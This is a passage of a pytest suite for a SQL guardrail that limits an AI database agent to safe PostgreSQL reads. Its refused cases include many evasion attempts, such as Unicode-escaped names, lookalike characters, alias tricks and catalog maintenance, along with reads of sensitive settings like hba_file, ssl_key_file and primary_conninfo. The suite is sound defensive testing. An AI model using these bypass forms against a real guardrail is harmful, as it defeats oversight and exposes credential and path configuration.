            "SELECT ('application_name').set_config",
        ],
    )
    def test_set_config_is_never_permitted(self, sql):
        reason = block_reason(sql)
        assert reason is not None and "set_config" in reason, sql


class TestPgSettingsIsAdmittedOnlyAsAFilteredRead:
    """``pg_settings`` lists every setting, sensitive ones included, so a statement reads it only
    as the single FROM item of its own SELECT, filtered on ``name`` by literal names on the
    permitted list or a ``LIKE 'prefix%'`` inside a permitted family. The agent's own reads, such
    as ``SELECT setting FROM pg_settings WHERE name IN ('max_connections', ...)``, keep working,
    in a scalar subquery too."""

    REASON = "pg_settings is permitted only as the single FROM item with a WHERE on name"

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT name, setting, unit, short_desc FROM pg_settings WHERE name = 'max_connections'",
            "SELECT * FROM pg_settings WHERE name IN ('max_connections', 'lock_timeout')",
            "SELECT name, setting FROM pg_settings WHERE name LIKE 'autovacuum%'",
            "SELECT name, setting FROM pg_settings WHERE name LIKE 'autovacuum_vacuum%'",
            "SELECT name FROM pg_settings WHERE name = 'max_connections' OR name LIKE 'autovacuum%'",
            "SELECT name FROM pg_settings WHERE name IN ('max_connections') AND source <> 'default'",
            "SELECT s.setting FROM pg_settings AS s WHERE s.name = 'wal_level'",
            "SELECT setting FROM pg_catalog.pg_settings WHERE pg_settings.name = 'wal_level'",
            "SELECT setting FROM pg_settings WHERE name = 'MAX_CONNECTIONS'",
            "SELECT setting FROM pg_settings WHERE name = 'max_connections'::text",
            "SELECT setting FROM pg_settings WHERE 'max_connections' = name",
            "SELECT name, setting FROM pg_settings WHERE name IN ('rds.rds_superuser_reserved_connections', 'max_prepared_transactions', 'track_io_timing', 'shared_buffers')",
            "SELECT (SELECT setting FROM pg_settings WHERE name = 'max_connections') AS m, 1",
            "SELECT setting::int FROM pg_settings WHERE name = 'max_connections' ORDER BY 1 LIMIT 1",
            "WITH c AS (SELECT setting FROM pg_settings WHERE name = 'wal_level') SELECT * FROM c",
            "SELECT name FROM pg_settings WHERE name = 'wal_level' UNION ALL SELECT name FROM pg_settings WHERE name = 'max_connections'",
            "EXPLAIN SELECT setting FROM pg_settings WHERE name = 'wal_level'",
            "SELECT * FROM pg_settings s JOIN pg_stat_activity a ON true "
            "WHERE s.name = 'max_connections'",
            "SELECT * FROM pg_settings s LEFT JOIN pg_roles r ON true WHERE s.name = 'wal_level'",
            "SELECT count(*) FROM pg_stat_activity a JOIN pg_settings s ON s.name = 'statement_timeout'",
            "SELECT s.setting FROM pg_stat_activity a LEFT JOIN pg_settings s ON s.name = 'wal_level'",
            "SELECT s.setting FROM pg_settings s RIGHT JOIN pg_stat_activity a ON s.name = 'wal_level'",
            "SELECT (SELECT coalesce(string_agg(distinct s.setting, ','), 'none') "
            "FROM pg_stat_activity a JOIN pg_settings s ON s.name = 'statement_timeout' "
            "WHERE a.application_name LIKE 'x%') AS st",
        ],
    )
    def test_a_filtered_read_of_permitted_settings_is_allowed(self, sql):
        assert block_reason(sql) is None, sql

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT * FROM pg_settings",
            "TABLE pg_settings",
            "SELECT * FROM pg_settings s",
            "SELECT * FROM pg_settings LIMIT 10",
            "SELECT * FROM pg_settings WHERE setting = 'on'",
            "SELECT * FROM pg_settings WHERE source = 'default'",
            "SELECT * FROM pg_settings WHERE name LIKE '%'",
            "SELECT * FROM pg_settings WHERE name LIKE 'auto%'",
            "SELECT * FROM pg_settings WHERE name LIKE 'data%'",
            "SELECT * FROM pg_settings WHERE name LIKE 'ssl%'",
            "SELECT * FROM pg_settings WHERE name LIKE '%vacuum%'",
            "SELECT * FROM pg_settings WHERE name LIKE '_utovacuum%'",
            "SELECT * FROM pg_settings WHERE name ILIKE 'autovacuum%'",
            "SELECT * FROM pg_settings WHERE name NOT LIKE 'autovacuum%'",
            "SELECT * FROM pg_settings WHERE name ~ 'autovacuum'",
            "SELECT * FROM pg_settings WHERE name <> 'max_connections'",
            "SELECT * FROM pg_settings WHERE name NOT IN ('max_connections')",
            "SELECT * FROM pg_settings WHERE NOT name = 'max_connections'",
            "SELECT * FROM pg_settings WHERE name = 'max_connections' OR true",
            "SELECT * FROM pg_settings WHERE name = 'max_connections' OR setting = 'on'",
            "SELECT * FROM pg_settings WHERE name = name",
            "SELECT * FROM pg_settings WHERE name = lower('MAX_CONNECTIONS')",
            "SELECT * FROM pg_settings WHERE name = ANY (ARRAY['max_connections'])",
            "SELECT * FROM pg_settings WHERE name IN (SELECT 'max_connections')",
            "SELECT * FROM pg_settings WHERE name IN ('max_connections', COALESCE(NULL, 'x'))",
            "SELECT * FROM pg_settings WHERE setting = 'max_connections'",
            "SELECT * FROM pg_settings WHERE pg_stat_activity.name = 'max_connections'",
            "SELECT * FROM pg_settings WHERE name = 'max_connections' OR name LIKE 'log%'",
            "SELECT * FROM ONLY pg_settings",
            'SELECT * FROM U&"pg\\005fsettings"',
            "SELECT * FROM pg_settings, pg_stat_activity WHERE name = 'max_connections'",
            "SELECT * FROM pg_settings s LEFT JOIN pg_stat_activity a ON s.name = 'wal_level'",
            "SELECT * FROM pg_stat_activity a RIGHT JOIN pg_settings s ON s.name = 'wal_level'",
            "SELECT * FROM pg_settings s FULL JOIN pg_stat_activity a ON s.name = 'wal_level'",
            "SELECT * FROM pg_stat_activity a JOIN pg_settings s ON a.application_name = 'x'",
            "SELECT * FROM pg_stat_activity a JOIN pg_settings s ON s.name = 'wal_level' OR true",
            "SELECT * FROM pg_stat_activity a JOIN pg_settings s ON name = 'wal_level'",
            "SELECT * FROM pg_stat_activity a JOIN pg_settings s ON a.query = s.name",
            "SELECT * FROM pg_settings s JOIN pg_settings t ON t.name = 'wal_level'",
            "SELECT * FROM (SELECT * FROM pg_settings) AS s WHERE s.name = 'max_connections'",
            "WITH c AS (SELECT * FROM pg_settings) SELECT * FROM c WHERE name = 'wal_level'",
            "SELECT 1 WHERE EXISTS (SELECT 1 FROM pg_settings)",
            "SELECT name FROM pg_settings WHERE name = 'wal_level' UNION ALL SELECT name FROM pg_settings",
            "SELECT (SELECT setting FROM pg_settings) AS m",
            "EXPLAIN SELECT * FROM pg_settings",
            "SELECT name, current_setting(name) FROM pg_settings WHERE name LIKE 'autovacuum%'",
        ],
    )
    def test_any_other_read_of_it_is_refused(self, sql):
        reason = block_reason(sql)
        assert reason is not None and (
            reason.startswith(self.REASON)
            or reason.startswith(TestASettingNameMustBeAListedLiteral.NOT_LISTED)
        ), (sql, reason)

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT * FROM pg_settings WHERE name = 'log_statement'",
            "SELECT * FROM pg_settings WHERE name IN ('max_connections', 'log_statement')",
            "SELECT * FROM pg_stat_activity a JOIN pg_settings s ON s.name = 'log_statement'",
        ],
    )
    def test_a_well_shaped_read_naming_an_unlisted_setting_is_refused_for_the_name(self, sql):
        reason = block_reason(sql)
        assert reason is not None and reason.startswith(self.UNLISTED), (sql, reason)
        assert "log_statement" in reason

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT * FROM pg_settings WHERE name = 'data_directory'",
            "SELECT * FROM pg_settings WHERE name IN ('max_connections', 'hba_file')",
            "SELECT * FROM pg_settings WHERE name = 'SSL_KEY_FILE'",
        ],
    )
    def test_a_sensitive_name_keeps_its_own_reason(self, sql):
        assert block_reason(sql) == "Reading sensitive configuration is not permitted"

    AGENT_READ = (
        "select name, setting, unit, source, boot_val, reset_val from pg_settings where name in "
        "('idle_in_transaction_session_timeout','autovacuum_vacuum_scale_factor',"
        "'autovacuum_vacuum_threshold','log_autovacuum_min_duration','max_slot_wal_keep_size',"
        "'rds.logical_replication')"
    )
    UNLISTED = "pg_settings names settings that are not on the permitted settings list"

    def test_the_sunday_agents_vacuum_settings_read_is_allowed(self):
        assert block_reason(self.AGENT_READ) is None
        assert read_only_block_reason(self.AGENT_READ, plan_only=True) is None

    def test_the_same_read_naming_log_directory_is_refused_as_sensitive(self):
        sql = self.AGENT_READ.replace("log_autovacuum_min_duration", "log_directory")
        assert block_reason(sql) == "Reading sensitive configuration is not permitted"

    def test_no_log_family_is_permitted(self):
        for name in ("log_autovacuum", "log_filename", "log_statement"):
            sql = f"SELECT setting FROM pg_settings WHERE name = '{name}'"
            assert block_reason(sql) is not None, name
        assert "log" not in allowlist._ALLOWED_SETTING_FAMILIES

    @pytest.mark.parametrize(
        ("sql", "named"),
        [
            ("SELECT setting FROM pg_settings WHERE name = 'log_statement'", ["log_statement"]),
            (
                "SELECT * FROM pg_settings WHERE name IN ('max_connections', 'log_statement', "
                "'log_connections')",
                ["log_statement", "log_connections"],
            ),
            (
                "SELECT * FROM pg_settings WHERE name = 'wal_level' OR name = 'Log_Statement'",
                ["log_statement"],
            ),
            (
                "SELECT * FROM pg_stat_activity a JOIN pg_settings s ON s.name = 'log_statement'",
                ["log_statement"],
            ),
        ],
    )
    def test_a_well_shaped_read_of_an_unlisted_setting_names_it(self, sql, named):
        reason = block_reason(sql)
        assert reason is not None and reason.startswith(self.UNLISTED), reason
        for name in named:
            assert name in reason
        assert not reason.startswith(self.REASON)
        assert "max_connections" in reason and "autovacuum" in reason

    def test_a_listed_name_is_not_reported_as_unlisted(self):
        sql = "SELECT * FROM pg_settings WHERE name IN ('max_connections', 'log_statement')"
        reason = block_reason(sql)
        assert reason is not None
        assert reason.split("Permitted:")[0].count("max_connections") == 0

    def test_a_wrongly_shaped_read_keeps_the_shape_message(self):
        for sql in (
            "SELECT * FROM pg_settings",
            "SELECT * FROM pg_settings WHERE name = lower('MAX_CONNECTIONS')",
            "SELECT * FROM pg_settings WHERE name LIKE 'log%'",
        ):
            reason = block_reason(sql)
            assert reason is not None and reason.startswith(self.REASON), (sql, reason)

    SENSITIVE = "Reading sensitive configuration is not permitted"

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT * FROM pg_settings WHERE name = 'log_statement' AND name = 'data_directory'",
            "SELECT * FROM pg_settings WHERE name = 'data_directory' AND name = 'log_statement'",
            "SELECT * FROM pg_settings WHERE name = U&'data\\005fdirectory' OR name = 'log_statement'",
            "SELECT * FROM pg_settings WHERE name = 'log_statement' AND name = U&'data\\005fdirectory'",
            "SELECT * FROM pg_settings WHERE name IN (U&'log\\005fstatement', U&'data\\005fdirectory')",
        ],
    )
    def test_a_sensitive_name_outranks_an_unlisted_one_in_every_combination(self, sql):
        assert block_reason(sql) == self.SENSITIVE

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT * FROM pg_settings WHERE NOT (name = 'log_statement' OR name = 'data_directory')",
            "SELECT * FROM pg_settings WHERE name NOT IN ('log_statement', 'data_directory')",
        ],
    )
    def test_a_negated_mix_is_refused_and_never_called_merely_unlisted(self, sql):
        reason = block_reason(sql)
        assert reason is not None and not reason.startswith(self.UNLISTED), reason

    def test_an_escaped_unlisted_name_is_named_as_the_server_reads_it(self):
        reason = block_reason("SELECT * FROM pg_settings WHERE name = U&'log\\005fstatement'")
        assert reason is not None and reason.startswith(self.UNLISTED)
        assert "log_statement" in reason

    def test_the_names_the_refusal_echoes_are_capped_in_number_and_length(self):
        names = [f"x{n}_" + "a" * 100 for n in range(8)]
        listed = ", ".join(f"'{name}'" for name in names)
        reason = block_reason(f"SELECT * FROM pg_settings WHERE name IN ({listed})")
        assert reason is not None and reason.startswith(self.UNLISTED)
        echoed = reason.split(": ", 1)[1].split(". ", 1)[0].split(", ")
        assert echoed[:5] == [name[:63] for name in names[:5]]
        assert echoed[5:] == ["and 3 more"]

    def test_a_repeated_unlisted_name_is_echoed_once(self):
        sql = "SELECT * FROM pg_settings WHERE name IN ('log_statement', 'LOG_STATEMENT')"
        reason = block_reason(sql)
        assert reason is not None
        assert reason.split("Permitted:")[0].count("log_statement") == 1

    def test_a_sensitive_name_beside_an_unlisted_one_stays_sensitive(self):
        sql = "SELECT * FROM pg_settings WHERE name IN ('log_statement', 'log_directory')"
        assert block_reason(sql) == "Reading sensitive configuration is not permitted"

    def test_like_with_an_escape_clause_is_refused(self):
        sql = "SELECT * FROM pg_settings WHERE name LIKE 'autovacuum%' ESCAPE '!'"
        assert block_reason(sql) is not None

    def test_the_refusal_names_the_permitted_settings(self):
        reason = block_reason("SELECT * FROM pg_settings")
        assert reason is not None
        for name in ("max_connections", "lock_timeout", "autovacuum"):
            assert name in reason

    def test_no_sensitive_setting_is_inside_a_permitted_family_or_on_the_list(self):
        families = allowlist._ALLOWED_SETTING_FAMILIES
        for name in allowlist._SENSITIVE_SETTINGS:
            assert name not in allowlist._ALLOWED_SETTINGS
            assert not name.startswith(tuple(families)), name

    def test_the_vacuum_status_tool_passes_the_rules(self):
        """``get_vacuum_status`` runs these three through the executor, which applies them."""
        from aurora_pg_guardrails import tools

        for sql in (
            tools._VACUUM_TABLES_SQL,
            tools._VACUUM_WRAPAROUND_SQL,
            tools._VACUUM_AUTOVAC_SQL,
        ):
            assert block_reason(sql) is None, sql


class TestAliasesAreMatchedExactly:
    """PostgreSQL keeps ``"S"`` and ``s`` apart, so a filter on one is not a filter on the other.
    The name is compared as the parser gives it (an unquoted name is already folded), never
    lower-cased again, so a Unicode letter that lower-cases to ASCII cannot stand in for it."""

    REASON = TestPgSettingsIsAdmittedOnlyAsAFilteredRead.REASON

    @pytest.mark.parametrize(
        "sql",
        [
            'SELECT "S".name, "S".setting FROM pg_settings "S", '
            "(SELECT 'work_mem' AS name) s WHERE s.name = 'work_mem'",
            'SELECT "S".name, "S".setting FROM pg_settings "S", pg_settings s '
            "WHERE s.name = 'work_mem' AND \"S\".name ~ '^data_dir'",
            'SELECT "S".name, "S".setting FROM pg_settings "S" '
            "JOIN (SELECT 'work_mem' AS name) s ON s.name = 'work_mem'",
            "SELECT * FROM pg_settings s WHERE \"S\".name = 'work_mem'",
            'SELECT * FROM pg_settings "s" JOIN pg_stat_activity "S" ON "S".name = \'work_mem\'',
            "SELECT * FROM pg_settings \"Pg_Settings\" WHERE pg_settings.name = 'work_mem'",
            "SELECT * FROM pg_settings \"K\" WHERE k.name = 'work_mem'",
            "SELECT * FROM pg_settings \"\u212a\" WHERE k.name = 'work_mem'",
            "SELECT * FROM pg_settings k WHERE \"\u212a\".name = 'work_mem'",
            "SELECT * FROM pg_settings \"\u212a\", (SELECT 'work_mem' AS name) k "
            "WHERE k.name = 'work_mem'",
            "SELECT * FROM pg_settings s JOIN (SELECT 'work_mem' AS name) t USING (name)",
            "SELECT * FROM pg_settings s NATURAL JOIN (SELECT 'work_mem' AS name) t",
            "SELECT * FROM pg_settings s(a, name) WHERE s.name = 'work_mem'",
            "SELECT * FROM pg_settings s(name, setting) WHERE name = 'work_mem'",
            "SELECT * FROM pg_settings AS s(setting, name) WHERE s.name = 'work_mem'",
        ],
    )
    def test_a_filter_on_another_relation_or_alias_does_not_count(self, sql):
        assert (block_reason(sql) or "").startswith(self.REASON), sql

    @pytest.mark.parametrize(
        "sql",
        [
            'SELECT "S".name FROM pg_settings "S" WHERE "S".name = \'work_mem\'',
            "SELECT S.name FROM pg_settings S WHERE s.name = 'work_mem'",
            'SELECT "\u212a".name FROM pg_settings "\u212a" WHERE "\u212a".name = \'work_mem\'',
            'SELECT "S".name FROM pg_settings "S" JOIN pg_stat_activity a ON "S".name = \'work_mem\'',
            'SELECT s.name FROM pg_settings s JOIN (SELECT 1) AS "S" ON true '
            "WHERE s.name = 'work_mem'",
        ],
    )
    def test_the_same_alias_is_credited(self, sql):
        assert block_reason(sql) is None, sql


class TestSettingNamesAreFoldedLikePostgreSQL:
    """PostgreSQL folds a setting's name by ASCII letters only. ``U+212A`` (the Kelvin sign) is
    not ``k`` there, though Python's ``lower`` makes it one."""

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT current_setting('trac\u212a_io_timing')",
            "SHOW trac\u212a_io_timing",
            'SHOW "trac\u212a_io_timing"',
            "SELECT * FROM pg_settings WHERE name = 'trac\u212a_io_timing'",
            "SELECT * FROM pg_settings WHERE name LIKE 'autovacuum%' OR name = 'trac\u212a_io_timing'",
        ],
    )
    def test_a_kelvin_sign_does_not_stand_in_for_k(self, sql):
        assert block_reason(sql) is not None, sql

    def test_an_ascii_upper_case_name_is_still_the_setting(self):
        assert block_reason("SELECT current_setting('TRACK_IO_TIMING')") is None


class TestAPlainNameIsATextCast:
    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT current_setting('work_mem'::public.text)",
            "SELECT current_setting('work_mem'::myschema.name)",
            "SELECT * FROM pg_settings WHERE name = 'work_mem'::public.text",
            "SELECT * FROM pg_settings WHERE name IN ('work_mem'::public.name)",
        ],
    )
    def test_a_type_that_only_looks_like_text_is_not_a_plain_name(self, sql):
        assert block_reason(sql) is not None, sql

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT current_setting('work_mem'::pg_catalog.text)",
            "SELECT current_setting('work_mem'::text)",
            "SELECT current_setting('work_mem'::pg_catalog.name)",
            "SELECT * FROM pg_settings WHERE name = 'work_mem'::pg_catalog.text",
        ],
    )
    def test_text_and_name_stay_plain(self, sql):
        assert block_reason(sql) is None, sql


class TestShowTakesTheSameListAsCurrentSetting:
    """``SHOW x`` reads what ``current_setting('x')`` does, so it takes the same list."""

    SENSITIVE = [
        "primary_conninfo",
        "recovery_end_command",
        "log_directory",
        "unix_socket_directories",
        "external_pid_file",
        "ssl_crl_dir",
        "archive_library",
        "promote_trigger_file",
        "stats_temp_directory",
        "log_filename",
    ]

    @pytest.mark.parametrize("name", SENSITIVE)
    @pytest.mark.parametrize(
        "template",
        [
            "SHOW {n}",
            'SHOW "{n}"',
            "SELECT current_setting('{n}')",
            "SELECT * FROM pg_settings WHERE name = '{n}'",
            "SELECT * FROM pg_settings WHERE name IN ('max_connections', '{n}')",
        ],
    )
    def test_a_path_command_or_credential_setting_is_sensitive(self, template, name):
        sql = template.format(n=name)
        assert block_reason(sql) == "Reading sensitive configuration is not permitted", sql

    @pytest.mark.parametrize(
        "sql",
        [
            "SHOW log_statement",
            "SHOW shared_preload_libraries",
            "SHOW search_path",
            "SHOW maintenance_work_mem",
            'SHOW "log_statement"',
            "SHOW session_authorization",
        ],
    )
    def test_a_setting_off_the_list_is_refused(self, sql):
        assert (block_reason(sql) or "").startswith("SHOW is permitted only with"), sql

    @pytest.mark.parametrize(
        "sql",
        [
            "SHOW max_connections",
            "SHOW statement_timeout",
            "SHOW lock_timeout",
            "SHOW idle_in_transaction_session_timeout",
            "SHOW wal_level",
            "SHOW transaction_read_only",
            "SHOW TRANSACTION ISOLATION LEVEL",
            "SHOW TIME ZONE",
            "SHOW server_version",
            "SHOW autovacuum_naptime",
            "SHOW AUTOVACUUM_FREEZE_MAX_AGE",
        ],
    )
    def test_the_shows_the_labs_make_stay_allowed(self, sql):
        assert block_reason(sql) is None, sql

    def test_the_labs_shows_are_on_the_list(self):
        root = require_workshop_repository()
        shown = set()
        for path in [*root.glob("labs/*/*.sql"), *root.glob("labs/*/psqlrc")]:
            shown |= {
                n.lower()
                for n in re.findall(r"^\s*SHOW\s+([a-z_]+)\s*;", path.read_text(), re.I | re.M)
            }
        assert shown, "the scan of the labs' files found no SHOW"
        assert sorted(n for n in shown if not allowlist._setting_is_listed(n)) == []


class TestMaintenanceNeedsAnExplicitTarget:
    """A VACUUM or ANALYZE with no table runs over every table, the system catalogs included, so
    no rule over the statement's names can say what it touches."""

    REASON = "needs an explicit table"

    @pytest.mark.parametrize(
        ("sql", "verb"),
        [
            ("VACUUM", "VACUUM"),
            ("ANALYZE", "ANALYZE"),
            ("VACUUM;", "VACUUM"),
            ("VACUUM (VERBOSE)", "VACUUM"),
            ("VACUUM (ANALYZE)", "VACUUM"),
            ("VACUUM FREEZE", "VACUUM"),
            ("VACUUM ANALYZE", "VACUUM"),
            ("ANALYZE VERBOSE", "ANALYZE"),
            ("ANALYZE(VERBOSE)", "ANALYZE"),
            ("/* all */ VACUUM", "VACUUM"),
        ],
    )
    def test_a_maintenance_statement_with_no_table_is_refused(self, sql, verb):
        reason = block_reason(sql)
        assert reason is not None and reason.startswith(verb) and self.REASON in reason, sql

    @pytest.mark.parametrize(
        "sql", ["VACUUM orders", "ANALYZE public.orders", "VACUUM (ANALYZE) orders, restaurants"]
    )
    def test_a_named_table_stays_allowed(self, sql):
        assert block_reason(sql) is None, sql


class TestTheFileViewsAreRefusedByName:
    """``pg_file_settings``, ``pg_hba_file_rules`` and ``pg_ident_file_mappings`` show the
    configuration files' contents. The relation PostgreSQL resolves decides, so a schema, quotes,
    case or a Unicode escape cannot hide one."""

    REASON = "Reading the server's configuration files is not permitted"

    @pytest.mark.parametrize("view", sorted(allowlist._CONFIG_FILE_VIEWS))
    @pytest.mark.parametrize(
        "template",
        [
            "SELECT * FROM {v}",
            "SELECT * FROM pg_catalog.{v}",
            "SELECT * FROM public.{v}",
            'SELECT * FROM "{v}"',
            'SELECT * FROM pg_catalog."{v}"',
            "SELECT * FROM {V}",
            "TABLE {v}",
            "SELECT f.* FROM {v} AS f",
            "SELECT count(*) FROM {v}",
            "WITH c AS (SELECT * FROM {v}) SELECT 1 FROM c",
            "SELECT (SELECT count(*) FROM {v})",
            "SELECT 1 WHERE EXISTS (SELECT 1 FROM {v})",
            "SELECT 1 FROM pg_stat_activity a JOIN {v} f ON true",
            "EXPLAIN SELECT * FROM {v}",
            "EXPLAIN (ANALYZE) SELECT * FROM {v}",
            "SELECT * FROM pg_stat_activity UNION ALL SELECT NULL, NULL FROM {v}",
        ],
    )
    def test_the_view_is_refused_however_it_is_spelled(self, template, view):
        sql = template.format(v=view, V=view.upper())
        assert block_reason(sql) == self.REASON, sql

    @pytest.mark.parametrize(
        "sql",
        [
            'SELECT * FROM U&"pg\\005ffile\\005fsettings"',
            'SELECT * FROM U&"pg\\005fhba\\005ffile\\005frules"',
            'SELECT * FROM pg_catalog.U&"pg\\005fident\\005ffile\\005fmappings"',
            'TABLE U&"pg\\005fhba\\005ffile\\005frules"',
            'EXPLAIN SELECT * FROM U&"pg\\005ffile\\005fsettings"',
        ],
    )
    def test_a_unicode_escaped_name_is_the_same_view(self, sql):
        assert block_reason(sql) == self.REASON, sql

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT * FROM pg_show_all_file_settings()",
            "SELECT * FROM pg_hba_file_rules()",
            "SELECT * FROM pg_ident_file_mappings()",
            "SELECT * FROM pg_show_all_settings()",
            "SELECT pg_catalog.pg_show_all_file_settings()",
        ],
    )
    def test_the_functions_behind_the_views_are_not_on_the_function_list(self, sql):
        assert "not on the diagnostic function allowlist" in (block_reason(sql) or ""), sql

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT 'pg_hba_file_rules' AS a_label",
            "SELECT relname FROM pg_class WHERE relname = 'pg_file_settings'",
            "SELECT * FROM pg_stat_activity WHERE query LIKE '%pg_hba_file_rules%'",
            "SELECT * FROM pg_roles",
            "SELECT name, setting FROM pg_settings WHERE name LIKE 'autovacuum%'",
        ],
    )
    def test_a_mention_that_reads_no_file_view_stays_allowed(self, sql):
        assert block_reason(sql) is None, sql


class TestMaintenanceNeverTakesAUnicodeEscape:
    """``VACUUM U&"pg\\005fauthid"`` names a catalog by escape, which a rule over the statement's
    text cannot see. A maintenance, REINDEX or CREATE INDEX statement takes no Unicode-escaped
    identifier or string, and its target is read from the tree."""

    ESCAPE = "Unicode-escaped identifiers and strings (U&) are not permitted in"
    CATALOG = "on system catalogs is not permitted"

    @pytest.mark.parametrize(
        ("sql", "verb"),
        [
            ('VACUUM U&"pg\\005fauthid"', "VACUUM"),
            ('VACUUM (ANALYZE) U&"pg\\005fauthid"', "VACUUM"),
            ('VACUUM U&"pg\\005fauthid" (U&"a")', "VACUUM"),
            ('VACUUM pg_catalog.U&"pg\\005fclass"', "VACUUM"),
            ('VACUUM U&"orders"', "VACUUM"),
            ("VACUUM U&\"orders\" UESCAPE '!'", "VACUUM"),
            ('ANALYZE U&"pg\\005fauthid"', "ANALYZE"),
            ('ANALYZE(VERBOSE) U&"pg\\005fauthid"', "ANALYZE"),
            ('ANALYZE orders (U&"total")', "ANALYZE"),
            ('REINDEX INDEX U&"pg\\005fclass\\005foid\\005findex"', "REINDEX"),
            ('REINDEX INDEX CONCURRENTLY U&"orders\\005fidx"', "REINDEX"),
            ('CREATE INDEX i ON U&"pg\\005fclass" (relname)', "CREATE INDEX"),
            ('CREATE INDEX U&"i" ON orders (a)', "CREATE INDEX"),
            ("CREATE INDEX i ON orders (a) WITH (fillfactor = U&'50')", "CREATE INDEX"),
            ('CREATE INDEX CONCURRENTLY i ON orders USING U&"btree" (a)', "CREATE INDEX"),
        ],
    )
    def test_a_unicode_escape_in_a_maintenance_statement_is_refused(self, sql, verb):
        reason = block_reason(sql)
        assert reason == f"{self.ESCAPE} {verb}", sql

    @pytest.mark.parametrize(
        ("sql", "verb"),
        [
            ("VACUUM pg_class", "VACUUM"),
            ('VACUUM "pg_class"', "VACUUM"),
            ("VACUUM PG_CLASS", "VACUUM"),
            ("VACUUM (ANALYZE) pg_catalog.pg_class", "VACUUM"),
            ('VACUUM "pg_catalog"."pg_class"', "VACUUM"),
            ("VACUUM pg_toast.pg_toast_1255", "VACUUM"),
            ("VACUUM pg_toast.orders", "VACUUM"),
            ("VACUUM pg_temp.orders", "VACUUM"),
            ("ANALYZE information_schema.orders", "ANALYZE"),
            ("VACUUM information_schema.tables", "VACUUM"),
            ("VACUUM /* note */ pg_class", "VACUUM"),
            ("ANALYZE pg_statistic", "ANALYZE"),
            ("ANALYZE(VERBOSE) pg_class", "ANALYZE"),
            ("ANALYZE orders, pg_class", "ANALYZE"),
            ("REINDEX INDEX pg_class_oid_index", "REINDEX"),
            ("REINDEX INDEX pg_catalog.pg_class_oid_index", "REINDEX"),
            ("CREATE INDEX evil ON pg_catalog.pg_class (relname)", "CREATE INDEX"),
            ("CREATE INDEX evil ON pg_attribute (attname)", "CREATE INDEX"),
        ],
    )
    def test_a_catalog_target_is_still_refused_by_its_resolved_name(self, sql, verb):
        assert block_reason(sql) == f"{verb} {self.CATALOG}", sql

    @pytest.mark.parametrize(
        "sql",
        [
            "VACUUM orders",
            "VACUUM (ANALYZE, VERBOSE) orders",
            "VACUUM FREEZE public.orders",
            'VACUUM "orders"',
            "ANALYZE orders (total)",
            "ANALYZE VERBOSE public.restaurants",
            "REINDEX INDEX CONCURRENTLY idx_o",
            "CREATE INDEX CONCURRENTLY idx_orders_customer ON orders (customer_id)",
            "CREATE UNIQUE INDEX idx_u ON public.orders (id)",
        ],
    )
    def test_a_plain_maintenance_statement_stays_allowed(self, sql):
        assert block_reason(sql) is None, sql

    def test_the_scanner_names_the_escape_exactly(self):
        """A text search for ``U&`` would also match a quoted ``'U&'``; the scanner's tokens do
        not, so a plain identifier that merely contains the characters stays allowed."""
        assert block_reason('VACUUM "U&orders"') is None
        assert block_reason("VACUUM orders") is None
        assert block_reason('VACUUM U&"orders"') == f"{self.ESCAPE} VACUUM"


class TestALongStatementIsRefusedBeforeItIsRead:
    """The text rules scan a statement once for every keyword in it, so their time grows with the
    square of its length: a 96,009-character statement took 14 s. The longest statement the agent
    has sent is 569 characters, so a plain refusal above 10,000 costs no legitimate read."""

    LIMIT = 10_000

    def test_a_statement_at_the_limit_is_read_as_before(self):
        sql = "SELECT 1" + " " * (self.LIMIT - len("SELECT 1"))
        assert len(sql) == self.LIMIT
        assert block_reason(sql) is None

    @pytest.mark.parametrize("length", [LIMIT + 1, 24_000, 96_009])
    def test_a_longer_statement_is_refused_with_a_plain_reason(self, length):
        sql = ("SELECT " + "update " * (length // 7 + 1))[:length]
        assert block_reason(sql) == (
            "A statement longer than 10,000 characters is not permitted; "
            "ask for less in one read, or split the question into shorter ones"
        )

    def test_the_refusal_comes_before_any_rule_runs(self, monkeypatch):
        def must_not_run(*args, **kwargs):
            raise AssertionError("a rule ran on a statement over the length limit")

        monkeypatch.setattr("aurora_pg_guardrails.allowlist.BLOCKED_PATTERNS", [])
        monkeypatch.setattr("aurora_pg_guardrails.allowlist._allowlist_check", must_not_run)
        assert block_reason("SELECT 1" + " " * self.LIMIT) is not None


PLAN_ONLY = (
    "EXPLAIN ANALYZE is not allowed: ANALYZE executes the statement. "
    "Only plan-only EXPLAIN is permitted."
)


class TestExplainAnalyzeIsRefusedForTheAgent:
    """The vendored ``execute_read_only_db_query`` refuses ``EXPLAIN ANALYZE`` after both checks
    pass, so the call ran and counted among the 30, not the 10 refusals. The agent's paths ask
    for ``plan_only``, and the refusal carries the tool's own reason. The plain allowlist is
    unchanged: ``explain_query_plan`` runs ``EXPLAIN (ANALYZE, ...)`` of a read through it."""

    @pytest.mark.parametrize(
        "sql",
        [
            "EXPLAIN ANALYZE SELECT * FROM orders WHERE id = 1",
            "EXPLAIN ANALYZE VERBOSE SELECT 1",
            "EXPLAIN (ANALYZE) SELECT 1",
            "EXPLAIN (ANALYZE, BUFFERS, FORMAT JSON) SELECT * FROM pg_stat_activity",
            "EXPLAIN (analyze false) SELECT 1",
            'EXPLAIN ("analyze") SELECT 1',
            "EXPLAIN(ANALYZE) SELECT 1",
            "EXPLAIN(ANALYZE,BUFFERS)SELECT 1",
            "/* diagnostic */ EXPLAIN (ANALYZE, BUFFERS) SELECT 1",
            "EXPLAIN ANALYZE WITH r AS (SELECT 1) SELECT * FROM r",
        ],
    )
    def test_explain_analyze_of_a_read_is_refused_with_the_tools_reason(self, sql):
        assert block_reason(sql) is None, "the plain allowlist admits it, as before"
        assert read_only_block_reason(sql) is None, "so does the advisory layer by default"
        assert read_only_block_reason(sql, plan_only=True) == PLAN_ONLY

    @pytest.mark.parametrize(
        "form", ["EXPLAIN {} SELECT 1", "EXPLAIN ({}) SELECT 1", "EXPLAIN({}) SELECT 1"]
    )
    def test_the_british_spelling_does_not_get_past_the_agents_checks(self, form):
        # Built from parts, so the rewrite sample in TestTheStatementTypeIsPostgresqls, which
